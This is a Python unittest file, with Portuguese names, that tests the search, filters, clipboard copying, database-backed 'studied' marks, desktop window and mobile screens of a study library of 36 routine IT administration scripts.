        self.assertTrue(all(hasattr(celular_bs, x) for x in ("ID", "TITULO", "RESUMO", "abrir", "agir")))
        for palavra in ("novo", "radar", "linkedin"):
            self.assertNotIn(palavra, (celular_bs.RESUMO + celular_bs.ID).lower())


class TestHigiene(SemBanco):
    def test_higiene_dos_arquivos_e_dos_textos(self):
        for caminho in MEUS_ARQUIVOS:
            with open(os.path.join(RAIZ, caminho), encoding="utf-8") as arquivo:
                conteudo = arquivo.read()
            self.assertIsNone(re.search(r"\d{9,}", conteudo), caminho)  # A faxina de privacidade confunde com CPF ou telefone
            self.assertIsNone(re.search(r"\b5\.0\.\d+\b", conteudo), caminho)  # Nenhum número de versão do app
            self.assertIsNone(re.search(r"[\w.+-]+" + ARROBA + r"[\w-]+\.[\w.-]+", conteudo), caminho)  # Nem e-mail
            if caminho.startswith("modules"):  # Nem o sinal sozinho: os scripts não têm nenhum, a conferência recusa e o arquivo que os guarda também não (só este teste usa decorador)
                self.assertNotIn(ARROBA, conteudo, caminho)
            self.assertIsNone(re.search(r"[A-Za-z]:\\+Users", conteudo), caminho)
            for ip in re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", conteudo):
                self.assertRegex(ip, r"^(192\.0\.2|198\.51\.100|203\.0\.113)\.\d{1,3}$", f"{caminho}: {ip}")  # Só endereços reservados para exemplos
            self.assertNotIn("\r", conteudo, caminho)
        refs = faxina.carregar_referencias(RAIZ, com_dados_locais=False)  # Sem ler nenhum dado do seu PC
        for caminho in MEUS_ARQUIVOS:
            with open(os.path.join(RAIZ, caminho), encoding="utf-8") as arquivo:
                self.assertEqual(faxina.verificar_texto(caminho.replace(os.sep, "/"), arquivo.read(), refs), [], caminho)

    def test_nenhum_script_nem_texto_cita_dado_pessoal_ou_endereco_real(self):
        for s in bs.SCRIPTS:
            for texto in (s.titulo, s.serve, s.quando, s.codigo, *s.funciona, *s.testar, *s.cuidados, s.pergunta, s.explicacao):
                self.assertNotIn(ARROBA, texto, s.id)
                self.assertIsNone(re.search(r"https?://|www\.|\.com\b|\.org\b|\.net\b|\.br\b", texto, re.I), (s.id, texto[:60]))
                self.assertIsNone(re.search(r"\(?\d{2}\)?[ -]?9?\d{4}-\d{4}", texto), (s.id, texto[:60]))  # Telefone


class TestBusca(SemBanco):
    def test_sem_filtro_devolve_todos_na_ordem_da_lista(self):
        self.assertEqual(bs.buscar(), list(bs.SCRIPTS))
        self.assertEqual(bs.buscar("  "), list(bs.SCRIPTS))
        self.assertEqual(bs.buscar("", bs.TODAS, bs.TODAS), list(bs.SCRIPTS))

    def test_filtros_de_linguagem_e_de_categoria(self):
        for linguagem, quantos in (("PowerShell", 14), ("Bash", 12), ("Python", 10)):
            achados = bs.buscar(linguagem=linguagem)
            self.assertEqual(len(achados), quantos)
            self.assertTrue(all(s.linguagem == linguagem for s in achados))
        for categoria in bs.CATEGORIAS:
            self.assertEqual({s.id for s in bs.buscar(categoria=categoria)}, {s.id for s in bs.SCRIPTS if s.categoria == categoria})
        juntos = bs.buscar(linguagem="Bash", categoria="Rede")
        self.assertEqual([s.id for s in juntos], ["sh_portas_escuta", "sh_ping_lista"])

    def test_a_busca_ignora_acento_e_maiuscula_e_exige_todas_as_palavras(self):
        self.assertIn("ps_espaco_disco", [s.id for s in bs.buscar("ESPAÇO livre")])
        self.assertIn("ps_espaco_disco", [s.id for s in bs.buscar("espaco LIVRE")])
        self.assertEqual(bs.buscar("quarentena")[0].id, "py_quarentena_antigos")
        self.assertIn("ps_backup_robocopy", [s.id for s in bs.buscar("robocopy")])
        self.assertTrue(bs.buscar("disco"))
        self.assertEqual(bs.buscar("disco xyzxyz"), [])  # Uma palavra que não existe derruba o resultado: todas precisam combinar

    def test_quem_tem_a_palavra_no_titulo_vem_antes(self):
        achados = bs.buscar("disco")
        com_titulo = [s for s in achados if "disco" in remover_acentos(s.titulo).lower()]
        self.assertTrue(com_titulo)
        self.assertEqual(achados[:len(com_titulo)], com_titulo)

    def test_sem_resultado_e_valor_que_nao_existe(self):
        self.assertEqual(bs.buscar("zzzz"), [])
        for ruim in ("Perl", "", None, "bash"):
            with self.assertRaises(ValueError, msg=ruim):
                bs.buscar(linguagem=ruim)
        for ruim in ("Hardware", "", None, "rede"):
            with self.assertRaises(ValueError, msg=ruim):
                bs.buscar(categoria=ruim)

    def test_script_que_nao_existe_e_erro_comum(self):
        for ruim in ("nada", None, 5, ["ps_espaco_disco"], "", "PS_ESPACO_DISCO"):
            with self.assertRaises(ValueError, msg=ruim):
                bs.script(ruim)


class TestTextosCopiados(SemBanco):
    def test_o_script_copiado_e_exatamente_o_codigo(self):
        for s in bs.SCRIPTS:
            self.assertEqual(bs.texto_do_script(s), s.codigo)

    def test_a_explicacao_copiada_tem_titulo_pergunta_e_resposta(self):
        for s in bs.SCRIPTS:
            texto = bs.texto_da_entrevista(s)
            self.assertTrue(texto.startswith(s.titulo + "\n\n"))
            self.assertIn(s.pergunta, texto)
            self.assertIn(s.explicacao, texto)
            self.assertEqual(texto, f"{s.titulo}\n\n{bs.entrevista(s)}")
            self.assertLess(len(texto), celular.MAX_COPIA)

    def test_topicos_e_progresso(self):
        self.assertEqual(bs.topicos(["a", "b"]), "• a\n• b")
        self.assertEqual(bs.texto_do_progresso(set()), "Estudei 0 de 36")
        self.assertEqual(bs.texto_do_progresso({"ps_espaco_disco", "nao_existe"}), "Estudei 1 de 36")  # Id que não existe não conta


class TestBanco(unittest.TestCase):
    def setUp(self):
        self.ambiente = AmbienteDeTeste()
        self.addCleanup(self.ambiente.encerrar)

    def meta(self):
        with cand_db._conexao() as con:
            return {l["chave"]: l["valor"] for l in con.execute("SELECT chave, valor FROM meta") if l["chave"].startswith(bs.PREFIXO)}

    def test_marcar_e_desmarcar_guardam_um_ou_zero_e_o_contador_acompanha(self):
        self.assertEqual(bs.estudados(), set())
        self.assertEqual(bs.progresso(), {"total": 36, "estudados": 0})
        self.assertEqual(bs.marcar("ps_espaco_disco"), 1)
        self.assertEqual(bs.marcar("sh_backup_tar", True), 2)
        self.assertEqual(self.meta(), {"biblioteca_scripts:ps_espaco_disco": "1", "biblioteca_scripts:sh_backup_tar": "1"})
        self.assertEqual(bs.estudados(), {"ps_espaco_disco", "sh_backup_tar"})
        self.assertEqual(bs.progresso(), {"total": 36, "estudados": 2})
        self.assertEqual(bs.texto_do_progresso(), "Estudei 2 de 36")
        self.assertEqual(bs.marcar("ps_espaco_disco", False), 1)
        self.assertEqual(self.meta()["biblioteca_scripts:ps_espaco_disco"], "0")
        self.assertEqual(bs.estudados(), {"sh_backup_tar"})
        self.assertEqual(bs.marcar("sh_backup_tar", True), 1)  # Marcar de novo não duplica nada

    def test_so_marcas_um_ou_zero_com_ids_do_pacote_vao_para_o_banco_nunca_texto(self):
        for s in bs.SCRIPTS[::5]:
            bs.marcar(s.id, True)
            bs.marcar(s.id, False)
            bs.marcar(s.id, True)
        for chave, valor in self.meta().items():
            self.assertIn(valor, ("0", "1"))
            self.assertIn(chave[len(bs.PREFIXO):], {s.id for s in bs.SCRIPTS})

    def test_id_que_nao_existe_e_erro_comum_e_nao_grava(self):
        for ruim in ("nada", None, 5, ["ps_espaco_disco"], "", "PS_ESPACO_DISCO", "ps_espaco_disco:x", "ps_espaco_disco ", "../ps_espaco_disco"):
            with self.assertRaises(ValueError, msg=ruim):
                bs.marcar(ruim, True)
        self.assertEqual(self.meta(), {})

    def test_valor_estragado_e_id_desconhecido_no_banco_nao_contam(self):
        for lixo in ("abc", "", "2", "True", "sim", "-1", "None"):
            cand_db.meta_salvar("biblioteca_scripts:ps_espaco_disco", lixo)
            self.assertEqual(bs.estudados(), set(), lixo)
        cand_db.meta_salvar("biblioteca_scripts:nao_existe_mais", "1")
        cand_db.meta_salvar("biblioteca-scripts:ps_espaco_disco", "1")  # Prefixo parecido, de outra coisa
        cand_db.meta_salvar("outra_coisa", "1")
        self.assertEqual(bs.estudados(), set())
        self.assertEqual(bs.progresso()["estudados"], 0)
        self.assertEqual(bs.marcar("ps_espaco_disco", True), 1)  # O próximo registro conserta

    def test_outras_chaves_do_banco_ficam_como_estao(self):
        cand_db.meta_salvar("outra_coisa", "guardado")
        bs.marcar("py_backup_zip", True)
        self.assertEqual(cand_db.meta_obter("outra_coisa", ""), "guardado")


class TestJanela(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.root = tkinter.Tk()
        cls.root.withdraw()

    @classmethod
    def tearDownClass(cls):
        cls.root.destroy()

    def setUp(self):
        self.ambiente = AmbienteDeTeste()
        self.addCleanup(self.ambiente.encerrar)

        class Escondida(ctk.CTkToplevel):  # Esconde a janela no instante em que ela nasce, antes de qualquer pintura
            def __init__(self, *args, **kwargs):
                super().__init__(*args, **kwargs)
                self.withdraw()
        self.comecar(mock.patch.object(ctk, "CTkToplevel", Escondida))
        # A área de transferência de quem usa o PC nunca é tocada: os dois métodos viram anotações
        self.limpar = self.comecar(mock.patch.object(tkinter.Misc, "clipboard_clear"))
        self.anexar = self.comecar(mock.patch.object(tkinter.Misc, "clipboard_append"))

    def comecar(self, patch):
        self.addCleanup(patch.stop)
        return patch.start()

    def abrir(self):
        refs = bs_gui.abrir(self.root)
        self.addCleanup(lambda: refs["dialogo"].winfo_exists() and refs["dialogo"].destroy())  # Um teste pode ter fechado a janela antes
        self.assertEqual(refs["dialogo"].state(), "withdrawn")
        return refs

    def quadros_visiveis(self, refs):
        return [nome for nome, quadro in refs["quadros"].items() if quadro.winfo_manager()]

    def linhas(self, refs):
        return list(refs["tabela"].get_children())

    def meta(self):
        with cand_db._conexao() as con:
            return {l["chave"]: l["valor"] for l in con.execute("SELECT chave, valor FROM meta") if l["chave"].startswith(bs.PREFIXO)}

    def desligados(self, refs):
        return [str(refs[nome].cget("state")) for nome in ("estudei", "copiar_script", "copiar_entrevista")]

    def test_abre_escondida_na_explicacao_com_os_36_scripts_nenhuma_marca_e_os_avisos(self):
        refs = self.abrir()
        self.assertEqual(refs["dialogo"].title(), bs.TITULO)
        self.assertEqual(self.quadros_visiveis(refs), ["intro"])
        self.assertEqual(self.linhas(refs), [s.id for s in bs.SCRIPTS])
        for s in bs.SCRIPTS:
            self.assertEqual(tuple(refs["tabela"].item(s.id, "values")), ("", s.linguagem, s.titulo))
        self.assertEqual(refs["contador"].cget("text"), "Estudei 0 de 36")
        self.assertEqual(refs["quantos"].cget("text"), "36 de 36 scripts na lista")
        self.assertEqual(refs["aviso"].cget("text"), AVISO_NA_TELA)
        for nome in ("Cola de comandos de TI", "Praticar SQL"):
            self.assertIn(nome, refs["outras"].cget("text"))
        self.assertEqual(self.desligados(refs), ["disabled"] * 3)
        self.assertEqual(refs["linguagem"].get(), bs.TODAS)
        self.assertEqual(refs["categoria"].get(), bs.TODAS)
        self.assertTrue(refs["dialogo"].bind("<Escape>"))

    def test_cada_script_escolhido_mostra_todas_as_partes_e_o_codigo_numa_caixa_so_de_leitura(self):
        refs = self.abrir()
        for s in bs.SCRIPTS:
            refs["selecionar"](s.id)
            self.assertEqual(self.quadros_visiveis(refs), ["detalhe"], s.id)
            self.assertEqual(refs["tabela"].selection(), (s.id,))
            self.assertEqual(refs["titulo"].cget("text"), s.titulo)
            self.assertEqual(refs["meta"].cget("text"), f"{s.linguagem} · {bs.NIVEIS[s.nivel]} · {s.categoria}")
            self.assertEqual(refs["modo"].cget("text"), bs.MODOS[s.modo])
            self.assertEqual(refs["serve"].cget("text"), s.serve)
            self.assertEqual(refs["quando"].cget("text"), s.quando)
            self.assertEqual(refs["codigo"].get("1.0", "end-1c"), s.codigo)
            self.assertEqual(refs["conferencia"].cget("text"), bs.linha_da_conferencia(s))
            self.assertEqual(refs["funciona"].cget("text"), bs.topicos(s.funciona))
            self.assertEqual(refs["testar"].cget("text"), bs.topicos(s.testar))
            self.assertEqual(refs["cuidados"].cget("text"), bs.topicos(s.cuidados))
            self.assertEqual(refs["entrevista"].cget("text"), bs.entrevista(s))
            self.assertEqual(self.desligados(refs), ["normal"] * 3)
        self.assertEqual(str(refs["codigo"].cget("state")), "disabled")
        refs["codigo"].insert("1.0", "texto digitado por engano")
        self.assertEqual(refs["codigo"].get("1.0", "end-1c"), s.codigo)  # Só leitura: o que se digita não entra
        self.assertEqual(refs["codigo"].cget("font").cget("family"), "Consolas")  # Fonte monoespaçada, para os recuos ficarem alinhados

    def test_clicar_na_lista_abre_o_script_e_o_mesmo_clique_de_novo_nao_refaz_nada(self):
        refs = self.abrir()
        refs["tabela"].selection_set("sh_ping_lista")
        refs["ao_selecionar"]()
        self.assertEqual(refs["estado"]["id"], "sh_ping_lista")
        self.assertEqual(refs["titulo"].cget("text"), bs.script("sh_ping_lista").titulo)
        refs["ao_selecionar"]()
        self.assertEqual(self.quadros_visiveis(refs), ["detalhe"])

    def test_filtros_de_linguagem_e_de_categoria_e_a_busca_refazem_a_lista(self):
        refs = self.abrir()
        refs["escolher_linguagem"]("Bash")
        self.assertEqual(self.linhas(refs), [s.id for s in bs.buscar(linguagem="Bash")])
        self.assertEqual(len(self.linhas(refs)), 12)
        refs["escolher_categoria"]("Rede")
        self.assertEqual(self.linhas(refs), ["sh_portas_escuta", "sh_ping_lista"])
        self.assertEqual(refs["quantos"].cget("text"), "2 de 36 scripts na lista")
        refs["escolher_linguagem"](bs.TODAS)
        refs["escolher_categoria"](bs.TODAS)
        refs["texto_busca"].set("espaço LIVRE")
        self.assertEqual(self.linhas(refs), [s.id for s in bs.buscar("espaço LIVRE")])
        self.assertIn("ps_espaco_disco", self.linhas(refs))
        refs["texto_busca"].set("zzzz")
        self.assertEqual(self.linhas(refs), [])
        self.assertIn("zzzz", refs["vazio"].cget("text"))
        self.assertEqual(self.quadros_visiveis(refs), ["intro"])
        self.assertEqual(refs["quantos"].cget("text"), "0 de 36 scripts na lista")
        refs["texto_busca"].set("")
        self.assertEqual(len(self.linhas(refs)), 36)
        self.assertEqual(refs["vazio"].cget("text"), "")

    def test_o_script_aberto_continua_aberto_se_ainda_esta_na_lista_e_senao_volta_a_explicacao(self):
        refs = self.abrir()
        refs["selecionar"]("ps_espaco_disco")
        refs["escolher_linguagem"]("PowerShell")
        self.assertEqual(self.quadros_visiveis(refs), ["detalhe"])
        self.assertEqual(refs["estado"]["id"], "ps_espaco_disco")
        self.assertEqual(refs["tabela"].selection(), ("ps_espaco_disco",))
        refs["escolher_linguagem"]("Bash")  # Saiu da lista
        self.assertEqual(self.quadros_visiveis(refs), ["intro"])
        self.assertIsNone(refs["estado"]["id"])
        self.assertEqual(self.desligados(refs), ["disabled"] * 3)

    def test_a_caixa_ja_estudei_grava_no_banco_atualiza_a_lista_e_o_contador_e_nao_vaza_para_outro_script(self):
        refs = self.abrir()
        refs["selecionar"]("sh_backup_tar")
        self.assertEqual(refs["estudei"].get(), 0)
        refs["estudei"].toggle()
        self.assertEqual(self.meta(), {"biblioteca_scripts:sh_backup_tar": "1"})
        self.assertEqual(refs["tabela"].set("sh_backup_tar", "Estudei"), "✔")
        self.assertEqual(refs["tabela"].set("sh_ping_lista", "Estudei"), "")
        self.assertEqual(refs["contador"].cget("text"), "Estudei 1 de 36")
        self.assertIn("✔", refs["retorno"].cget("text"))
        refs["selecionar"]("sh_ping_lista")
        self.assertEqual(refs["estudei"].get(), 0)
        refs["selecionar"]("sh_backup_tar")
        self.assertEqual(refs["estudei"].get(), 1)
        refs["estudei"].toggle()
        self.assertEqual(self.meta(), {"biblioteca_scripts:sh_backup_tar": "0"})
        self.assertEqual(refs["tabela"].set("sh_backup_tar", "Estudei"), "")
        self.assertEqual(refs["contador"].cget("text"), "Estudei 0 de 36")

    def test_as_marcas_ficam_guardadas_quando_a_janela_fecha_e_abre_de_novo(self):
        refs = self.abrir()
        refs["selecionar"]("py_json_config")
        refs["estudei"].toggle()
        refs["fechar"]()
        self.assertFalse(refs["dialogo"].winfo_exists())
        outra = self.abrir()
        self.assertEqual(outra["tabela"].set("py_json_config", "Estudei"), "✔")
        self.assertEqual(outra["contador"].cget("text"), "Estudei 1 de 36")
        outra["selecionar"]("py_json_config")
        self.assertEqual(outra["estudei"].get(), 1)

    def test_os_botoes_copiam_o_script_e_a_explicacao_sem_mexer_na_area_de_transferencia_de_verdade(self):
        refs = self.abrir()
        refs["copiar_script"].invoke()  # Nada escolhido: o botão está desligado
        refs["copiar"]("script")
        self.anexar.assert_not_called()
        s = bs.script("py_backup_zip")
        refs["selecionar"](s.id)
        refs["copiar_script"].invoke()
        self.limpar.assert_called_once_with()
        self.anexar.assert_called_once_with(s.codigo)
        self.assertIn("copiado", refs["retorno"].cget("text"))
        refs["copiar_entrevista"].invoke()
        self.assertEqual(self.anexar.call_args[0][0], bs.texto_da_entrevista(s))
        self.assertEqual(self.limpar.call_count, 2)
        self.assertIn("Explicação copiada", refs["retorno"].cget("text"))

    def test_banco_ocupado_a_caixa_volta_ao_que_estava_e_a_janela_continua(self):
        refs = self.abrir()
        refs["selecionar"]("ps_espaco_disco")
        with mock.patch.object(cand_db, "_conexao", side_effect=RuntimeError("banco ocupado")):
            refs["estudei"].toggle()
            self.assertEqual(refs["estudei"].get(), 0)  # Voltou: a caixa não pode dizer que guardou o que não guardou
            self.assertIn("Não consegui guardar", refs["retorno"].cget("text"))
        self.assertEqual(self.meta(), {})
        refs["estudei"].toggle()  # Banco de volta: agora grava
        self.assertEqual(self.meta(), {"biblioteca_scripts:ps_espaco_disco": "1"})

    def test_abre_mesmo_com_o_banco_ocupado_so_sem_as_marcas(self):
        with mock.patch.object(cand_db, "_conexao", side_effect=RuntimeError("banco ocupado")):
            refs = self.abrir()
            self.assertIn("não estão disponíveis", refs["contador"].cget("text"))
            self.assertEqual(len(self.linhas(refs)), 36)
            refs["selecionar"]("sh_inventario")
            self.assertEqual(refs["estudei"].get(), 0)
            refs["copiar_script"].invoke()
            self.anexar.assert_called_once_with(bs.script("sh_inventario").codigo)  # Copiar não depende do banco

    def test_fechar_pelo_botao_e_pela_funcao_do_esc(self):
        refs = self.abrir()
        refs["botao_fechar"].invoke()
        self.assertFalse(refs["dialogo"].winfo_exists())
        refs = self.abrir()
        refs["fechar"]()
        self.assertFalse(refs["dialogo"].winfo_exists())


class TestCelular(unittest.TestCase):
    def setUp(self):
        self.ambiente = AmbienteDeTeste()
        self.addCleanup(self.ambiente.encerrar)

    def tela(self, acao="abrir", dados=None, campos=None):
        """A tela como a página do celular a receberia: depois da conferência do motor (limite de blocos, ações e nomes de campo)."""
        bruta = celular_bs.abrir() if acao == "abrir" else celular_bs.agir(acao, dados or {}, campos or {})
        tela = celular.validar(bruta)
        self.assertEqual([b.get("texto") for b in tela["blocos"]], [b.get("texto") for b in bruta["blocos"]])  # A conferência não cortou nenhum texto nem cópia
        self.assertEqual(len(tela["blocos"]), len(bruta["blocos"]))
        self.assertEqual([[i["rotulo"] for i in b.get("itens", [])] for b in tela["blocos"]], [[i["rotulo"] for i in b.get("itens", [])] for b in bruta["blocos"]])
        return tela

    def itens(self, tela):
        return [i for b in tela["blocos"] if b["t"] == "opcoes" for i in b["itens"]]

    def textos(self, tela):
        return "\n".join(b["texto"] for b in tela["blocos"] if b["t"] in ("texto", "secao", "aviso"))

    def bloco(self, tela, tipo):
        return [b for b in tela["blocos"] if b["t"] == tipo]

    def meta(self):
        with cand_db._conexao() as con:
            return {l["chave"]: l["valor"] for l in con.execute("SELECT chave, valor FROM meta") if l["chave"].startswith(bs.PREFIXO)}

    def test_identidade_e_resumo_da_funcao(self):
        self.assertEqual(celular_bs.ID, "biblioteca_scripts")
        self.assertEqual(celular_bs.TITULO, "📃 Biblioteca de scripts de TI")
        self.assertGreaterEqual(len(celular_bs.RESUMO), 25)
        self.assertTrue(celular_bs.RESUMO.endswith("."))
        self.assertEqual(celular_bs.abrir()["titulo"], celular_bs.TITULO)

    def test_a_tela_inicial_tem_as_3_linguagens_o_progresso_os_avisos_e_a_nota_da_fonte(self):
        tela = self.tela()
        self.assertEqual([(i["rotulo"], i["acao"], i["dados"]) for i in self.itens(tela)],
                         [("PowerShell (14 scripts)", "lista", {"l": "PowerShell"}), ("Bash (12 scripts)", "lista", {"l": "Bash"}), ("Python (10 scripts)", "lista", {"l": "Python"})])
        texto = self.textos(tela)
        for parte in ("Estudei 0 de 36.", AVISO_NA_TELA, bs.OUTRAS_FUNCOES, bs.introducao()):
            self.assertIn(parte, texto)
        self.assertIn("Cola de comandos de TI", texto)
        self.assertIn("Praticar SQL", texto)
        self.assertIn("não é monoespaçada", texto)  # O celular avisa que a fonte dele deixa o código torto
        self.assertFalse(tela["manter"])

    def test_a_lista_de_cada_linguagem_traz_os_scripts_na_ordem_com_nivel_e_categoria(self):
        for linguagem in bs.LINGUAGENS:
            tela = self.tela("lista", {"l": linguagem})
            achados = bs.buscar(linguagem=linguagem)
            self.assertEqual([(i["rotulo"], i["acao"], i["dados"], i["detalhe"]) for i in self.itens(tela)],
                             [(s.titulo, "ver", {"id": s.id}, f"{bs.NIVEIS[s.nivel]} · {s.categoria}") for s in achados])
            self.assertIn(AVISO_NA_TELA, self.textos(tela))
            botao, = self.bloco(tela, "botao")
            self.assertEqual((botao["acao"], botao["dados"]), ("abrir", {}))

    def test_a_tela_de_cada_um_dos_36_scripts_passa_pela_conferencia_e_traz_tudo(self):
        for s in bs.SCRIPTS:
            tela = self.tela("ver", {"id": s.id})
            self.assertLessEqual(len(tela["blocos"]), celular.MAX_BLOCOS, s.id)
            texto = self.textos(tela)
            for parte in (s.titulo, s.serve, s.quando, s.codigo, bs.topicos(s.funciona), bs.topicos(s.testar), bs.topicos(s.cuidados), bs.entrevista(s), bs.MODOS[s.modo],
                          bs.linha_da_conferencia(s), AVISO_NA_TELA, "não é monoespaçada"):
                self.assertIn(parte, texto, s.id)
            self.assertEqual([(b["rotulo"], b["texto"]) for b in self.bloco(tela, "copiar")],
                             [("📋 Copiar o script", s.codigo), ("📋 Copiar a explicação da entrevista", bs.texto_da_entrevista(s))])
            marca, = self.bloco(tela, "marca")
            self.assertEqual((marca["acao"], marca["dados"], marca["marcado"]), ("estudei", {"id": s.id}, False))
            voltar, = self.bloco(tela, "botao")
            self.assertEqual((voltar["acao"], voltar["dados"]), ("lista", {"l": s.linguagem}))
            self.assertFalse(tela["manter"])  # Abrir um script começa no topo da página

    def test_o_fluxo_inteiro_linguagem_lista_script_marcar_e_voltar_guarda_a_marca_no_pc(self):
        inicio = self.tela()
        bash = next(i for i in self.itens(inicio) if i["dados"] == {"l": "Bash"})
        lista = self.tela(bash["acao"], bash["dados"])
        item = next(i for i in self.itens(lista) if i["dados"] == {"id": "sh_backup_tar"})
        self.assertEqual(item["rotulo"], bs.script("sh_backup_tar").titulo)
        script = self.tela(item["acao"], item["dados"])
        marca, = self.bloco(script, "marca")
        marcada = self.tela(marca["acao"], {**marca["dados"], "marcada": True})  # Como a página faz: os dados do botão e a escolha
        self.assertTrue(marcada["manter"])  # A página fica na mesma altura
        self.assertTrue(self.bloco(marcada, "marca")[0]["marcado"])
        self.assertEqual(self.meta(), {"biblioteca_scripts:sh_backup_tar": "1"})
        voltou = self.tela("lista", {"l": "Bash"})
        self.assertEqual(next(i["rotulo"] for i in self.itens(voltou) if i["dados"] == {"id": "sh_backup_tar"}), "✔ " + bs.script("sh_backup_tar").titulo)
        self.assertIn("Estudei 1 de 36.", self.textos(self.tela()))
        desmarcada = self.tela("estudei", {"id": "sh_backup_tar", "marcada": False})
        self.assertFalse(self.bloco(desmarcada, "marca")[0]["marcado"])
        self.assertEqual(self.meta(), {"biblioteca_scripts:sh_backup_tar": "0"})
        self.assertIn("Estudei 0 de 36.", self.textos(self.tela()))

    def test_dados_impossiveis_dao_erro_comum_e_nao_gravam_nada(self):
        for dados in ({}, {"l": "Perl"}, {"l": None}, {"l": ["Bash"]}, {"l": "bash"}, {"l": 5}):
            with self.assertRaises(ValueError, msg=dados):
                celular_bs.agir("lista", dados, {})
        for dados in ({}, {"id": "nada"}, {"id": None}, {"id": 5}, {"id": ["sh_backup_tar"]}, {"id": "SH_BACKUP_TAR"}):
            with self.assertRaises(ValueError, msg=dados):
                celular_bs.agir("ver", dados, {})
            with self.assertRaises(ValueError, msg=dados):
                celular_bs.agir("estudei", {**dados, "marcada": True}, {})
        for marcada in ("true", 1, 0, None, "", [True]):
            with self.assertRaises(ValueError, msg=marcada):
                celular_bs.agir("estudei", {"id": "sh_backup_tar", "marcada": marcada}, {})
        with self.assertRaises(ValueError):
            celular_bs.agir("estudei", {"id": "sh_backup_tar"}, {})
        self.assertEqual(self.meta(), {})

    def test_acao_desconhecida_volta_para_a_tela_inicial(self):
        self.assertEqual(celular_bs.agir("abrir_nada", {}, {}), celular_bs.abrir())
        self.assertEqual(celular_bs.agir("abrir", {}, {}), celular_bs.abrir())

    def test_banco_ocupado_as_telas_abrem_e_a_marca_que_nao_ficou_e_dita(self):
        with mock.patch.object(cand_db, "_conexao", side_effect=RuntimeError("banco ocupado")):
            self.assertIn("Não consegui ler as marcas", self.textos(self.tela()))
            self.assertEqual(len(self.itens(self.tela("lista", {"l": "Python"}))), 10)
            tela = self.tela("estudei", {"id": "ps_espaco_disco", "marcada": True})
            self.assertTrue(tela["manter"])
            self.assertIn("Não consegui guardar a marca agora", self.textos(tela))
            self.assertFalse(self.bloco(tela, "marca")[0]["marcado"])  # Não diz que marcou o que não marcou
            self.assertEqual(self.bloco(tela, "aviso")[0]["ok"], False)
        self.assertEqual(self.meta(), {})


if __name__ == "__main__":
    unittest.main()
